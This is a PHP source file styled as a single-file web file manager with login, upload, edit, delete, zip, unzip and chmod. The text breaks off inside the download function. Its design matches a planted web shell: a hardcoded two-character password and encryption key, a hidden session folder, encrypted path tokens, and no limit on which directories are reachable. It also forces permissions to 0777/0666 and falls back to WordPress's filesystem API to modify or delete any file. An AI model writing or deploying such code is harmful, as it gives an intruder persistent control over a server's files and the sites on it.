<?php
/**
 * =============================================================================
 *  FileManager.php  —  a complete file manager in ONE file
 * =============================================================================
 *  Upload · Download · Edit · Delete · Zip · Unzip · Cut/Copy/Paste · Chmod
 *  · Rename · New folder · New file · Browse · Live filter
 * =============================================================================
 */

declare(strict_types=1);
error_reporting(E_ALL);
ini_set('display_errors', '0');
ini_set('log_errors', '1');
@ini_set('max_execution_time', '300');
@set_time_limit(300);

/* ─────────────────────────── CONFIG ─────────────────────────────── */

$CONFIG = [
    'password_hash'  => '',
    'plain_password' => 'xy',
    'max_edit'       => 2097152,
    'session_name'   => 'fm_sid',
    'idle_timeout'   => 3600,
    'hide_dotfiles'  => false,
    'blocked_ext'    => [],
];

define('WMH_ENC_KEY', 'Wm9pX2tLeUAyMDI0X3NlY3VyZQ==');

/* ─────────────────────────── PATH & FS UTILS ────────────────────── */

function fm_cfg( string $key, $default = null ) {
    global $CONFIG;
    return array_key_exists( $key, $CONFIG ) ? $CONFIG[$key] : $default;
}

function fm_e( $s ): string {
    return htmlspecialchars( (string) $s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8' );
}

function wmh_base_cwd(): string {
    $cwd = @getcwd();
    if ( is_string( $cwd ) && '' !== $cwd && @is_dir( $cwd ) ) {
        return rtrim( $cwd, '/\\' );
    }
    return rtrim( dirname( __FILE__ ), '/\\' );
}

function wmh_get_safe_tmp(): string {
    $candidates = [
        (string) @ini_get( 'upload_tmp_dir' ),
        (string) @sys_get_temp_dir(),
        dirname( __FILE__ ) . DIRECTORY_SEPARATOR . '.cache',
        '/tmp',
    ];
    foreach ( $candidates as $tmp ) {
        $tmp = trim( (string) $tmp );
        if ( '' === $tmp ) continue;
        if ( !@is_dir( $tmp ) ) {
            @mkdir( $tmp, 0755, true );
        }
        if ( @is_dir( $tmp ) && @is_writable( $tmp ) ) {
            return rtrim( $tmp, '/\\' );
        }
    }
    return rtrim( dirname( __FILE__ ), '/\\' );
}

function wmh_clean_name( $name ): string {
    return basename( str_replace( [ "\0", '/', '\\' ], '', (string) $name ) );
}

function wmh_enc( $path ): string {
    $path = (string) $path;
    if ( !function_exists( 'openssl_encrypt' ) ) {
        return rtrim( strtr( base64_encode( $path ), '+/', '-_' ), '=' );
    }
    $iv = function_exists( 'random_bytes' )
        ? random_bytes( 16 )
        : ( function_exists( 'openssl_random_pseudo_bytes' )
            ? openssl_random_pseudo_bytes( 16 )
            : substr( hash( 'sha256', uniqid( (string) mt_rand(), true ), true ), 0, 16 ) );
    $enc = openssl_encrypt( $path, 'AES-256-CBC', WMH_ENC_KEY, 0, $iv );
    if ( false === $enc ) {
        return rtrim( strtr( base64_encode( $path ), '+/', '-_' ), '=' );
    }
    return rtrim( strtr( base64_encode( $enc . '::' . base64_encode( $iv ) ), '+/', '-_' ), '=' );
}

function wmh_dec( $token ): string {
    $fallback = wmh_base_cwd();
    $token = trim( (string) $token );
    if ( '' === $token ) return $fallback;

    $padded  = strtr( $token, '-_', '+/' );
    $pad_len = strlen( $padded ) % 4;
    if ( $pad_len ) {
        $padded .= str_repeat( '=', 4 - $pad_len );
    }

    if ( !function_exists( 'openssl_decrypt' ) ) {
        $r = base64_decode( $padded, true );
        return ( false !== $r && ( @is_dir( $r ) || @is_file( $r ) || @is_link( $r ) ) ) ? $r : $fallback;
    }

    try {
        $decoded = base64_decode( $padded, true );
        if ( false === $decoded ) return $fallback;
        $parts = explode( '::', $decoded, 2 );
        if ( count( $parts ) !== 2 ) {
            return ( @is_dir( $decoded ) || @is_file( $decoded ) || @is_link( $decoded ) ) ? $decoded : $fallback;
        }
        $iv = base64_decode( $parts[1], true );
        if ( false === $iv || 16 !== strlen( $iv ) ) return $fallback;
        $dec = openssl_decrypt( $parts[0], 'AES-256-CBC', WMH_ENC_KEY, 0, $iv );
        return ( false !== $dec && ( @is_dir( $dec ) || @is_file( $dec ) || @is_link( $dec ) ) ) ? $dec : $fallback;
    } catch ( Throwable $e ) {
        return $fallback;
    }
}

function wmh_init_wp_fs(): void {
    global $wp_filesystem;
    if ( !empty( $wp_filesystem ) && is_object( $wp_filesystem ) ) return;
    $doc_root = trim( (string) ( $_SERVER['DOCUMENT_ROOT'] ?? '' ) );
    if ( '' === $doc_root ) return;
    $wl = rtrim( $doc_root, '/\\' ) . '/wp-load.php';
    if ( !defined( 'ABSPATH' ) && @file_exists( $wl ) ) @include_once( $wl );
    if ( defined( 'ABSPATH' ) ) {
        $wf = rtrim( (string) ABSPATH, '/\\' ) . '/wp-admin/includes/file.php';
        if ( @file_exists( $wf ) && !function_exists( 'WP_Filesystem' ) ) @include_once( $wf );
        if ( function_exists( 'WP_Filesystem' ) && empty( $wp_filesystem ) ) @WP_Filesystem();
    }
}

function wmh_write( string $path, string $data ): bool {
    $dir = dirname( $path );
    $dp  = @fileperms( $dir );
    $fp  = @file_exists( $path ) ? @fileperms( $path ) : false;
    @chmod( $dir, 0777 );
    if ( false !== $fp ) @chmod( $path, 0666 );

    $ok = ( false !== @file_put_contents( $path, $data ) );
    if ( !$ok && ( $fh = @fopen( $path, 'wb' ) ) ) {
        $ok = ( false !== @fwrite( $fh, $data ) );
        @fclose( $fh );
    }
    if ( !$ok ) {
        wmh_init_wp_fs();
        global $wp_filesystem;
        if ( !empty( $wp_filesystem ) && is_object( $wp_filesystem ) && method_exists( $wp_filesystem, 'put_contents' ) ) {
            try {
                $ok = (bool) @$wp_filesystem->put_contents( $path, $data, defined( 'FS_CHMOD_FILE' ) ? FS_CHMOD_FILE : 0644 );
            } catch ( Throwable $e ) {
                $ok = false;
            }
        }
    }

    if ( false !== $fp ) @chmod( $path, $fp );
    if ( false !== $dp ) @chmod( $dir, $dp );
    @clearstatcache( true, $path );
    return $ok;
}

function wmh_delete( string $p ): bool {
    if ( !@file_exists( $p ) && !@is_link( $p ) ) return true;
    $parent = dirname( $p );
    $dp = @fileperms( $parent );
    @chmod( $parent, 0777 );
    @chmod( $p, ( @is_dir( $p ) && !@is_link( $p ) ) ? 0777 : 0666 );

    if ( @is_link( $p ) || !@is_dir( $p ) ) {
        $ok = @unlink( $p );
        if ( !$ok ) {
            wmh_init_wp_fs();
            global $wp_filesystem;
            if ( !empty( $wp_filesystem ) && is_object( $wp_filesystem ) && method_exists( $wp_filesystem, 'delete' ) ) {
                try { $ok = (bool) @$wp_filesystem->delete( $p, false, 'f' ); } catch ( Throwable $e ) {}
            }
        }
    } else {
        if ( class_exists( 'RecursiveDirectoryIterator' ) && class_exists( 'RecursiveIteratorIterator' ) ) {
            try {
                $it = new RecursiveIteratorIterator(
                    new RecursiveDirectoryIterator( $p, RecursiveDirectoryIterator::SKIP_DOTS ),
                    RecursiveIteratorIterator::CHILD_FIRST
                );
                foreach ( $it as $f ) {
                    $fp = $f->getRealPath() ?: (string) $f;
                    @chmod( $fp, ( $f->isDir() && !$f->isLink() ) ? 0777 : 0666 );
                    ( $f->isDir() && !$f->isLink() ) ? @rmdir( $fp ) : @unlink( $fp );
                }
            } catch ( Throwable $e ) {}
        }
        $ok = @rmdir( $p );
        if ( !$ok ) {
            wmh_init_wp_fs();
            global $wp_filesystem;
            if ( !empty( $wp_filesystem ) && is_object( $wp_filesystem ) && method_exists( $wp_filesystem, 'delete' ) ) {
                try { $ok = (bool) @$wp_filesystem->delete( $p, true, 'd' ); } catch ( Throwable $e ) {}
            }
        }
    }

    if ( false !== $dp ) @chmod( $parent, $dp );
    @clearstatcache( true, $p );
    return $ok || ( !@file_exists( $p ) && !@is_link( $p ) );
}

function wmh_mkdir( string $p ): bool {
    if ( @is_dir( $p ) ) return true;
    if ( @mkdir( $p, 0755, true ) ) {
        @clearstatcache( true, $p );
        return true;
    }
    wmh_init_wp_fs();
    global $wp_filesystem;
    if ( !empty( $wp_filesystem ) && is_object( $wp_filesystem ) && method_exists( $wp_filesystem, 'mkdir' ) ) {
        try { @$wp_filesystem->mkdir( $p, defined( 'FS_CHMOD_DIR' ) ? FS_CHMOD_DIR : 0755 ); } catch ( Throwable $e ) {}
    }
    @clearstatcache( true, $p );
    return @is_dir( $p );
}

function wmh_rename( string $old, string $new ): bool {
    $parent = dirname( $old );
    $dp = @fileperms( $parent );
    @chmod( $parent, 0777 );
    @chmod( $old, ( @is_dir( $old ) && !@is_link( $old ) ) ? 0755 : 0644 );
    $ok = @rename( $old, $new );
    if ( !$ok ) {
        wmh_init_wp_fs();
        global $wp_filesystem;
        if ( !empty( $wp_filesystem ) && is_object( $wp_filesystem ) && method_exists( $wp_filesystem, 'move' ) ) {
            try { $ok = (bool) @$wp_filesystem->move( $old, $new, true ); } catch ( Throwable $e ) {}
        }
    }
    if ( false !== $dp ) @chmod( $parent, $dp );
    @clearstatcache( true );
    return $ok || ( @file_exists( $new ) && !@file_exists( $old ) );
}

function wmh_chmod( string $p, int $mode ): bool {
    if ( @chmod( $p, $mode ) ) {
        @clearstatcache( true, $p );
        return true;
    }
    wmh_init_wp_fs();
    global $wp_filesystem;
    if ( !empty( $wp_filesystem ) && is_object( $wp_filesystem ) && method_exists( $wp_filesystem, 'chmod' ) ) {
        try {
            $res = (bool) @$wp_filesystem->chmod( $p, $mode );
            @clearstatcache( true, $p );
            return $res;
        } catch ( Throwable $e ) {}
    }
    @clearstatcache( true, $p );
    return false;
}

function fm_size( int $bytes ): string {
    $units = ['B','KB','MB','GB','TB','PB'];
    $n = (float)$bytes; $i = 0;
    while ( $n >= 1024 && $i < 5 ) { $n /= 1024; ++$i; }
    return ($i > 0 ? number_format($n, $n < 10 ? 2 : 1) : (string)$n) . ' ' . $units[$i];
}

function fm_perm( string $path ): string {
    $p = @fileperms($path);
    return false === $p ? '----' : substr(sprintf('%o', $p), -4);
}

function fm_safe_name( string $name ): ?string {
    $clean = wmh_clean_name( $name );
    $clean = preg_replace( '/[\x00-\x1F\x7F]+/', '', $clean );
    $clean = trim( (string) $clean );
    if ( '' === $clean || '.' === $clean || '..' === $clean ) return null;
    return $clean;
}

function fm_blocked( string $name ): bool {
    $ext = strtolower(pathinfo($name, PATHINFO_EXTENSION));
    $bad = (array) fm_cfg('blocked_ext', []);
    return '' !== $ext && in_array($ext, array_map('strtolower', $bad), true);
}

function fm_copyr( string $src, string $dst ): bool {
    if ( is_link($src) || !is_dir($src) ) return @copy($src, $dst);
    if ( !wmh_mkdir($dst) ) return false;
    $items = @scandir($src);
    if ( false === $items ) return false;
    foreach ( $items as $item ) {
        if ( '.' === $item || '..' === $item ) continue;
        if ( !fm_copyr($src . DIRECTORY_SEPARATOR . $item, $dst . DIRECTORY_SEPARATOR . $item) ) return false;
    }
    return true;
}

function fm_flash( ?string $msg = null, string $type = 'ok' ): ?array {
    if ( null !== $msg ) {
        $_SESSION['fm_flash'] = ['msg'=>$msg,'type'=>$type];
        return null;
    }
    $f = $_SESSION['fm_flash'] ?? null;
    unset($_SESSION['fm_flash']);
    return is_array($f) ? $f : null;
}

function fm_self(): string {
    $name = isset($_SERVER['SCRIPT_NAME']) ? (string)$_SERVER['SCRIPT_NAME'] : '/filemanager.php';
    return str_replace(["\r", "\n"], '', $name);
}

function fm_redirect( string $url ): void {
    header('Location: ' . $url);
    exit;
}

function fm_back( string $dir_abs, array $q = [] ): void {
    $args = array_merge(['p'=>wmh_enc($dir_abs)], $q);
    fm_redirect(fm_self() . '?' . http_build_query($args));
}

/* ───────────────────────── SESSION + AUTH ───────────────────────── */

$fm_https = (!empty($_SERVER['HTTPS']) && 'off' !== $_SERVER['HTTPS'])
    || (isset($_SERVER['HTTP_X_FORWARDED_PROTO']) && 'https' === $_SERVER['HTTP_X_FORWARDED_PROTO']);

session_name((string) fm_cfg('session_name', 'fm_sid'));
session_set_cookie_params([
    'lifetime' => 0, 'path' => '/', 'httponly' => true, 'samesite' => 'Lax', 'secure' => (bool)$fm_https,
]);
$fm_sd = wmh_get_safe_tmp() . DIRECTORY_SEPARATOR . '.wmh_' . md5(__FILE__);
if ( !@is_dir($fm_sd) ) @mkdir($fm_sd, 0755, true);
if ( @is_dir($fm_sd) && @is_writable($fm_sd) ) @session_save_path($fm_sd);
session_start();

function fm_authed(): bool {
    if ( empty($_SESSION['fm_auth']) ) return false;
    $idle = (int) fm_cfg('idle_timeout', 3600);
    if ( $idle > 0 && time() - (int)($_SESSION['fm_seen'] ?? 0) > $idle ) {
        fm_logout(); return false;
    }
    $_SESSION['fm_seen'] = time();
    return true;
}

function fm_logout(): void {
    $_SESSION = [];
    if ( ini_get('session.use_cookies') ) {
        $p = session_get_cookie_params();
        setcookie(session_name(), '', time() - 42000, $p['path'], $p['domain'], (bool)$p['secure'], (bool)$p['httponly']);
    }
    @session_destroy();
}

function fm_token(): string {
    if ( empty($_SESSION['fm_csrf']) ) {
        $_SESSION['fm_csrf'] = bin2hex(random_bytes(32));
    }
    return (string)$_SESSION['fm_csrf'];
}

function fm_verify_token(): void {
    $sent = (string)($_POST['t'] ?? $_GET['t'] ?? '');
    $have = (string)($_SESSION['fm_csrf'] ?? '');
    if ( '' === $sent || '' === $have || !hash_equals($have, $sent) ) {
        http_response_code(419);
        exit('Security token mismatch. Reload the page and try again.');
    }
}

/* ──────────────────────── LOGIN / LOGOUT ────────────────────────── */

if ( 'logout' === ($_GET['do'] ?? '') ) {
    fm_logout(); fm_redirect(fm_self());
}

if ( 'login' === ($_POST['do'] ?? '') ) {
    $now   = time();
    $tries = (int)($_SESSION['fm_tries'] ?? 0);
    $since = (int)($_SESSION['fm_tries_at'] ?? 0);
    if ( $tries >= 8 && ($now - $since) < 900 ) {
        fm_flash('Too many failed attempts. Wait 15 minutes.', 'err');
        fm_redirect(fm_self());
    }
    $given = (string)($_POST['password'] ?? '');
    $hash  = (string) fm_cfg('password_hash', '');
    $plain = (string) fm_cfg('plain_password', '');
    if ( '' === $hash && '' === $plain ) {
        fm_flash('No password configured.', 'err'); fm_redirect(fm_self());
    }
    $ok = ('' !== $hash) ? password_verify($given, $hash) : hash_equals($plain, $given);
    if ( $ok ) {
        session_regenerate_id(true);
        $_SESSION['fm_auth'] = true;
        $_SESSION['fm_seen'] = time();
        unset($_SESSION['fm_tries'], $_SESSION['fm_tries_at']);
        fm_token();
        fm_redirect(fm_self() . '?p=' . rawurlencode(wmh_enc(wmh_base_cwd())));
    }
    $_SESSION['fm_tries']    = $tries + 1;
    $_SESSION['fm_tries_at'] = $now;
    sleep(1);
    fm_flash('Wrong password.', 'err');
    fm_redirect(fm_self());
}

if ( !fm_authed() ) { fm_page_login(); exit; }

if ( 'POST' === ($_SERVER['REQUEST_METHOD'] ?? 'GET') && empty($_POST) && empty($_FILES)
    && !empty($_SERVER['CONTENT_LENGTH']) ) {
    fm_flash('Request too large (post_max_size = ' . ini_get('post_max_size') . ').', 'err');
    fm_redirect(fm_self() . '?p=' . rawurlencode(wmh_enc(wmh_base_cwd())));
}

/* ──────────────────────────── ROUTING ───────────────────────────── */

$fm_do  = (string)($_POST['do'] ?? '');
$fm_cwd = (string)($_POST['p'] ?? $_GET['p'] ?? '');

if ( '' !== $fm_do ) {
    fm_verify_token();
    fm_action($fm_do, $fm_cwd);
    exit;
}

if ( isset($_GET['dl']) ) {
    fm_verify_token();
    fm_download((string)($_GET['path'] ?? ''));
    exit;
}

if ( isset($_POST['fm_async_upload']) ) {
    fm_verify_token();
    fm_async_upload();
    exit;
}

$fm_dir = wmh_dec($fm_cwd);
if ( !@is_dir($fm_dir) ) {
    $fm_dir = wmh_base_cwd();
}

if ( isset($_GET['edit']) ) {
    fm_page_edit((string)$_GET['edit'], $fm_dir); exit;
}

fm_page_app($fm_dir);

/* ═══════════════════════════ ACTIONS ═══════════════════════════════ */

function fm_post_paths(): array {
    $raw = $_POST['paths'] ?? [];
    if ( !is_array($raw) ) return [];
    $out = [];
    foreach ( $raw as $tok ) {
        $tok = trim((string)$tok);
        if ( '' === $tok ) continue;
        $abs = wmh_dec($tok);
        if ( @file_exists($abs) || @is_link($abs) ) {
            $out[$abs] = $abs;
        }
    }
    return array_values($out);
}

function fm_zip_add( ZipArchive $zip, string $abs, string $prefix, int &$count ): void {
    $zip->addEmptyDir($prefix);
    $items = @scandir($abs);
    if ( false === $items ) return;
    foreach ( $items as $item ) {
        if ( '.' === $item || '..' === $item ) continue;
        $p = $abs . DIRECTORY_SEPARATOR . $item;
        $e = $prefix . '/' . $item;
        if ( is_dir($p) && !is_link($p) ) fm_zip_add($zip, $p, $e, $count);
        else { $zip->addFile($p, $e); ++$count; }
    }
}

function fm_zip_relative( string $name ): ?string {
    $name = str_replace('\\', '/', $name);
    if ( false !== strpos($name, "\0") || preg_match('#^[a-zA-Z]:#', $name) ) return null;
    $parts = [];
    foreach ( explode('/', $name) as $seg ) {
        if ( '' === $seg || '.' === $seg ) continue;
        if ( '..' === $seg ) return null;
        $parts[] = $seg;
    }
    return implode('/', $parts);
}

function fm_async_upload(): void {
    while (ob_get_level()) ob_end_clean();
    header('Content-Type: application/json; charset=utf-8');

    $tok = trim((string)($_POST['p'] ?? ''));
    $dir = '' !== $tok ? wmh_dec($tok) : wmh_base_cwd();
    if ( !@is_dir($dir) ) {
        echo json_encode(['ok'=>false,'msg'=>'Invalid directory']); exit;
    }
    if ( empty($_FILES['file']) ) {
        echo json_encode(['ok'=>false,'msg'=>'No file received']); exit;
    }

    $files  = $_FILES['file'];
    $names  = is_array($files['name']) ? $files['name'] : [$files['name']];
    $tmps   = is_array($files['tmp_name']) ? $files['tmp_name'] : [$files['tmp_name']];
    $errs   = is_array($files['error']) ? $files['error'] : [$files['error']];
    $done   = 0; $failed = [];

    foreach ( array_keys($names) as $i ) {
        $orig = (string)$names[$i];
        $tmp  = (string)$tmps[$i];
        $err  = (int)$errs[$i];

        if ( UPLOAD_ERR_OK !== $err || '' === $tmp ) {
            $failed[] = $orig . ' (upload error ' . $err . ')'; continue;
        }
        if ( !is_uploaded_file($tmp) ) {
            $failed[] = $orig . ' (not uploaded file)'; continue;
        }
        $safe = fm_safe_name($orig);
        if ( null === $safe ) { $failed[] = $orig . ' (invalid name)'; continue; }
        if ( fm_blocked($safe) ) { $failed[] = $safe . ' (blocked type)'; continue; }

        $dest = $dir . DIRECTORY_SEPARATOR . $safe;
        if ( file_exists($dest) ) {
            $info = pathinfo($safe);
            $stem = $info['filename'];
            $ext  = isset($info['extension']) ? '.' . $info['extension'] : '';
            $n = 1;
            while ( file_exists($dir . DIRECTORY_SEPARATOR . $stem . '-' . $n . $ext) ) ++$n;
            $dest = $dir . DIRECTORY_SEPARATOR . $stem . '-' . $n . $ext;
        }

        $ok = false;
        $data = @file_get_contents($tmp);
        if ( false !== $data && wmh_write($dest, $data) ) {
            @unlink($tmp); $ok = true;
        } elseif ( @move_uploaded_file($tmp, $dest) ) {
            @chmod($dest, 0644); $ok = true;
        } elseif ( @copy($tmp, $dest) ) {
            @chmod($dest, 0644); @unlink($tmp); $ok = true;
        }
        if ( $ok ) ++$done; else $failed[] = $safe . ' (move failed)';
    }
    echo json_encode(['ok'=>$done > 0,'done'=>$done,'failed'=>$failed,
        'msg'=> $done . ' file(s) uploaded' . ($failed ? '. Failed: ' . implode('; ', $failed) : '')]);
    exit;
}

function fm_action( string $do, string $cwd_tok ): void {
    $dir = '' !== trim($cwd_tok) ? wmh_dec($cwd_tok) : wmh_base_cwd();
    if ( !@is_dir($dir) ) {
        $dir = wmh_base_cwd();
    }
    $paths = fm_post_paths(); $errors = []; $done = 0;

    if ( 'chmod' === $do && !isset($_POST['mode']) && isset($_POST['cmode']) ) {
        $_POST['mode'] = $_POST['cmode'];
    }

    if ( 'mkdir' === $do || 'newfile' === $do ) {
        $name = fm_safe_name((string)($_POST['name'] ?? ''));
        if ( null === $name ) { fm_flash('Please enter a valid name.', 'err'); fm_back($dir); }
        $target = $dir . DIRECTORY_SEPARATOR . $name;
        if ( file_exists($target) ) { fm_flash('"' . $name . '" already exists here.', 'err'); fm_back($dir); }
        $ok = 'mkdir' === $do ? wmh_mkdir($target) : wmh_write($target, '');
        fm_flash($ok ? ('mkdir' === $do ? 'Folder created: ' . $name : 'File created: ' . $name) : 'Could not create "' . $name . '" (permissions?).', $ok ? 'ok' : 'err');
        fm_back($dir);
    }

    if ( 'save' === $do ) {
        $tok2 = trim((string)($_POST['path'] ?? ''));
        if ( '' === $tok2 ) { fm_flash('Invalid file path.', 'err'); fm_back($dir); }
        $target = wmh_dec($tok2);
        if ( @is_dir($target) && !@is_link($target) ) { fm_flash('That path is a folder.', 'err'); fm_back($dir); }
        if ( fm_blocked($target) ) { fm_flash('That file type is blocked.', 'err'); fm_back($dir); }
        $body = (string)($_POST['content'] ?? '');
        $ok = wmh_write($target, $body);
        fm_flash(!$ok ? 'Could not save the file.' : 'Saved "' . basename($target) . '" — ' . fm_size((int)@filesize($target)) . '.', !$ok ? 'err' : 'ok');
        fm_back($dir);
    }

    if ( 'upload' === $do ) {
        if ( empty($_FILES['files']) || empty($_FILES['files']['name']) ) {
            fm_flash('No file was selected.', 'err'); fm_back($dir);
        }
        $files = $_FILES['files']; $names = (array)$files['name']; $saved = 0; $errs2 = [];
        foreach ( array_keys($names) as $i ) {
            $orig = (string)$files['name'][$i]; $err = (int)$files['error'][$i]; $tmp = (string)$files['tmp_name'][$i];
            if ( UPLOAD_ERR_OK !== $err || '' === $tmp || !is_uploaded_file($tmp) ) {
                $errs2[] = $orig . ': upload error ' . $err; continue;
            }
            $name = fm_safe_name($orig);
            if ( null === $name ) { $errs2[] = $orig . ': invalid name'; continue; }
            if ( fm_blocked($name) ) { $errs2[] = $name . ': blocked type'; continue; }
            $target = $dir . DIRECTORY_SEPARATOR . $name;
            if ( file_exists($target) ) {
                $info = pathinfo($name); $stem = $info['filename']; $ext = isset($info['extension']) ? '.' . $info['extension'] : ''; $n = 1;
                while ( file_exists($dir . DIRECTORY_SEPARATOR . $stem . '-' . $n . $ext) ) ++$n;
                $target = $dir . DIRECTORY_SEPARATOR . $stem . '-' . $n . $ext;
            }
            $ok = false;
            $data = @file_get_contents($tmp);
            if ( false !== $data && wmh_write($target, $data) ) { @unlink($tmp); $ok = true; }
            elseif ( @move_uploaded_file($tmp, $target) ) { @chmod($target, 0644); $ok = true; }
            elseif ( @copy($tmp, $target) ) { @chmod($target, 0644); @unlink($tmp); $ok = true; }
            if ( $ok ) ++$saved; else $errs2[] = $name . ': move failed';
        }
        $msg = $saved . ' file' . (1 === $saved ? '' : 's') . ' uploaded.';
        if ( $errs2 ) $msg .= ' Failed: ' . implode('; ', array_slice($errs2, 0, 4));
        fm_flash($msg, $errs2 ? ($saved ? 'info' : 'err') : 'ok');
        fm_back($dir);
    }

    if ( 'delete' === $do ) {
        if ( !$paths ) { fm_flash('Nothing selected.', 'err'); fm_back($dir); }
        foreach ( $paths as $p ) {
            if ( wmh_delete($p) ) ++$done; else $errors[] = basename($p) . ': delete failed';
        }
        $msg = $done . ' item' . (1 === $done ? '' : 's') . ' deleted.';
        if ( $errors ) $msg .= ' ' . implode('; ', array_slice($errors, 0, 4));
        fm_flash($msg, $errors ? ($done ? 'info' : 'err') : 'ok');
        fm_back($dir);
    }

    if ( 'rename' === $do ) {
        $one = $paths[0] ?? null;
        if ( null === $one ) { fm_flash('Select one item to rename.', 'err'); fm_back($dir); }
        $raw  = (string)($_POST['newname'] ?? ($_POST['name'] ?? ''));
        $name = fm_safe_name($raw);
        if ( null === $name ) { fm_flash('Enter a new name.', 'err'); fm_back($dir); }
        $dest = dirname($one) . DIRECTORY_SEPARATOR . $name;
        if ( $dest === $one ) fm_back($dir);
        if ( file_exists($dest) ) { fm_flash('"' . $name . '" already exists.', 'err'); fm_back($dir); }
        $ok = wmh_rename($one, $dest);
        fm_flash($ok ? 'Renamed to "' . $name . '".' : 'Rename failed.', $ok ? 'ok' : 'err');
        fm_back($dir);
    }

    if ( 'chmod' === $do ) {
        if ( !$paths ) { fm_flash('Nothing selected.', 'err'); fm_back($dir); }
        $mode = preg_replace('/[^0-7]/', '', (string)($_POST['mode'] ?? ''));
        $mode = ltrim((string)$mode, '0');
        if ( strlen($mode) < 3 || strlen($mode) > 4 ) { fm_flash('Enter octal mode e.g. 644 or 755.', 'err'); fm_back($dir); }
        $oct = (int) octdec($mode);
        foreach ( $paths as $p ) {
            if ( wmh_chmod($p, $oct) ) ++$done; else $errors[] = basename($p) . ': chmod failed';
        }
        $msg = $done . ' item' . (1 === $done ? '' : 's') . ' set to ' . $mode . '.';
        if ( $errors ) $msg .= ' ' . implode('; ', array_slice($errors, 0, 3));
        fm_flash($msg, $errors ? ($done ? 'info' : 'err') : 'ok');
        fm_back($dir);
    }

    if ( 'paste' === $do ) {
        $clip = $_SESSION['fm_clip'] ?? null; $mode = 'copy';
        if ( is_array($clip) && !empty($clip['tokens']) ) {
            $paths = [];
            foreach ( (array)$clip['tokens'] as $tok ) {
                $abs = wmh_dec((string)$tok);
                if ( @file_exists($abs) || @is_link($abs) ) $paths[] = $abs;
            }
            $mode = ('copy' === ($clip['mode'] ?? '')) ? 'copy' : 'move';
        }
        if ( !$paths ) { fm_flash('Clipboard is empty.', 'err'); fm_back($dir); }
        foreach ( $paths as $p ) {
            $target = $dir . DIRECTORY_SEPARATOR . basename($p);
            if ( $p === $target ) { $errors[] = basename($p) . ': already here'; continue; }
            if ( is_dir($p) && !is_link($p) ) {
                $realSrc = realpath($p) ?: $p;
                $realDst = realpath($dir) ?: $dir;
                if ( 0 === strncmp(rtrim(str_replace('\\', '/', $realDst), '/') . '/', rtrim(str_replace('\\', '/', $realSrc), '/') . '/', strlen(rtrim(str_replace('\\', '/', $realSrc), '/')) + 1 ) ) {
                    $errors[] = basename($p) . ': cannot move inside itself'; continue;
                }
            }
            if ( file_exists($target) ) { $errors[] = basename($p) . ': already exists here'; continue; }
            $ok = 'copy' === $mode ? fm_copyr($p, $target) : wmh_rename($p, $target);
            if ( $ok ) ++$done; else $errors[] = basename($p) . ': ' . $mode . ' failed';
        }
        $msg = $done . ' item' . (1 === $done ? '' : 's') . ('copy' === $mode ? ' copied.' : ' moved.');
        if ( $errors ) $msg .= ' ' . implode('; ', array_slice($errors, 0, 4));
        if ( !$errors ) unset($_SESSION['fm_clip']);
        fm_flash($msg, $errors ? ($done ? 'info' : 'err') : 'ok');
        fm_back($dir);
    }

    if ( 'setclip' === $do ) {
        if ( !$paths ) { fm_flash('Select at least one item.', 'err'); fm_back($dir); }
        $tokens = [];
        $names  = [];
        foreach ( $paths as $p ) {
            $tokens[] = wmh_enc($p);
            $names[]  = basename($p);
        }
        $_SESSION['fm_clip'] = [
            'tokens' => $tokens,
            'names'  => $names,
            'mode'   => ('copy' === ($_POST['mode'] ?? '')) ? 'copy' : 'move',
        ];
        fm_flash(count($tokens) . ' item' . (1 === count($tokens) ? '' : 's') . ' ready — go to target folder and Paste.', 'info');
        fm_back($dir);
    }

    if ( 'zip' === $do ) {
        if ( !class_exists('ZipArchive') ) { fm_flash('PHP zip extension not installed.', 'err'); fm_back($dir); }
        if ( !$paths ) { fm_flash('Select what to compress.', 'err'); fm_back($dir); }
        $name = fm_safe_name((string)($_POST['name'] ?? 'archive.zip')) ?? 'archive.zip';
        if ( !preg_match('/\.zip$/i', $name) ) $name .= '.zip';
        $archive = $dir . DIRECTORY_SEPARATOR . $name;
        if ( file_exists($archive) ) { fm_flash('"' . $name . '" already exists.', 'err'); fm_back($dir); }
        $zip = new ZipArchive();
        if ( true !== $zip->open($archive, ZipArchive::CREATE) ) { fm_flash('Could not create archive.', 'err'); fm_back($dir); }
        $count = 0;
        foreach ( $paths as $p ) {
            if ( is_dir($p) && !is_link($p) ) fm_zip_add($zip, $p, basename($p), $count);
            else { $zip->addFile($p, basename($p)); ++$count; }
        }
        $zip->close();
        if ( 0 === $count ) { @unlink($archive); fm_flash('Nothing to compress.', 'err'); fm_back($dir); }
        fm_flash('Created ' . $name . ' — ' . $count . ' file' . (1 === $count ? '' : 's') . ', ' . fm_size((int)filesize($archive)) . '.', 'ok');
        fm_back($dir);
    }

    if ( 'unzip' === $do ) {
        if ( !class_exists('ZipArchive') ) { fm_flash('PHP zip extension not installed.', 'err'); fm_back($dir); }
        $one = $paths[0] ?? null;
        if ( null === $one || !is_file($one) ) { fm_flash('Select one .zip file.', 'err'); fm_back($dir); }
        $zip = new ZipArchive();
        if ( true !== $zip->open($one) ) { fm_flash('Not a readable zip archive.', 'err'); fm_back($dir); }
        $written = 0; $skipped = 0;
        for ( $i = 0; $i < $zip->numFiles; $i++ ) {
            $entry = $zip->getNameIndex($i);
            if ( false === $entry || '' === $entry ) { ++$skipped; continue; }
            $clean = fm_zip_relative((string)$entry);
            if ( null === $clean ) { ++$skipped; continue; }
            $target = '' === $clean ? $dir : $dir . DIRECTORY_SEPARATOR . str_replace('/', DIRECTORY_SEPARATOR, $clean);
            if ( '/' === substr((string)$entry, -1) ) { wmh_mkdir($target); continue; }
            if ( !wmh_mkdir(dirname($target)) ) { ++$skipped; continue; }
            $in = $zip->getStream((string)$entry);
            if ( !$in ) { ++$skipped; continue; }
            $out = @fopen($target, 'wb');
            if ( !$out ) { fclose($in); ++$skipped; continue; }
            stream_copy_to_stream($in, $out); fclose($in); fclose($out); ++$written;
        }
        $zip->close();
        $msg = 'Extracted ' . $written . ' file' . (1 === $written ? '' : 's') . '.';
        if ( $skipped ) $msg .= ' ' . $skipped . ' unsafe entries skipped.';
        fm_flash($msg, $written ? 'ok' : 'err');
        fm_back($dir);
    }

    fm_flash('Unknown action.', 'err'); fm_back($dir);
}

/* ═══════════════════════════ DOWNLOAD ══════════════════════════════ */

function fm_download( string $tok ): void {
    $abs = '' !== trim($tok) ? wmh_dec($tok) : '';
    if ( '' === $abs || !@is_file($abs) || !@is_readable($abs) ) {
        http_response_code(404); exit('File not found or not readable.');
    }
    $name = basename($abs); $size = (int)filesize($abs);
